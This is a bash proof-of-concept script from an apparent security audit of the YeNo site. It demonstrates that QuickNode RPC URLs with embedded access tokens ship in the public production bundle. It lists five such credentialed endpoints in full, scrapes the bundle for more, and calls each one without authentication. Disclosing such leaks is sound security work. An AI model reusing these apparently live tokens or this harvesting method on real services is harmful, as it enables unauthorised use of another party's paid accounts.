#!/usr/bin/env bash
# PoC: hardcoded QuickNode RPC credentials in YeNo production bundles.
# Read-only verification (eth_chainId). No state-changing RPC is used.
# Finding: MEDIUM-01, see yeno_report.txt

set -u

RPC=(
  "Base|https://ancient-lingering-scion.base-mainnet.quiknode.pro/5b9caadcad2e889386dfabe8b136ee2e7f4cb899/"
  "Ethereum|https://practical-sleek-tab.ethereum-mainnet.quiknode.pro/838c98a52b0ee62193d2504e66dcc708a42d624d/"
  "Polygon|https://necessary-special-resonance.matic.quiknode.pro/629c6e1ba318168d085a5936a1fddcd187224fae/"
  "Arbitrum|https://proportionate-chaotic-aura.arbitrum-mainnet.quiknode.pro/9125d81625cdfba8545add24b86311878ac27982/"
  "BSC|https://clean-holy-mound.bsc.quiknode.pro/a5ac16586af5ba1eb0b8844acc1ffc7cc30d79ae/"
)

echo "== 1. credentials are embedded in the public production bundle =="
BUNDLE=$(curl -s https://yeno.market/ | grep -oE 'assets/index-[A-Za-z0-9_-]+\.js' | head -n1)
echo "bundle: https://yeno.market/${BUNDLE:-<not found>}"
if [ -n "${BUNDLE:-}" ]; then
  curl -s "https://yeno.market/${BUNDLE}" \
    | grep -oE 'https://[a-z0-9-]+\.(base-mainnet|ethereum-mainnet|matic|arbitrum-mainnet|bsc)\.quiknode\.pro/[a-f0-9]+/?' \
    | sort -u || echo "no quiknode URLs in current bundle (may have rotated)"
fi

echo
echo "== 2. unauthenticated use of each endpoint (no Origin/Referer/auth) =="
for entry in "${RPC[@]}"; do
  name="${entry%%|*}"
  url="${entry#*|}"
  printf '%-10s ' "$name"
  curl -sS -m 15 -X POST -H 'Content-Type: application/json' \
    --data '{"jsonrpc":"2.0","id":1,"method":"eth_chainId","params":[]}' "$url" \
    -w ' [HTTP %{http_code}]\n'
done

echo
echo "== expected chain IDs =="
echo "Base 0x2105 | Ethereum 0x1 | Polygon 0x89 | Arbitrum 0xa4b1 | BSC 0x38"
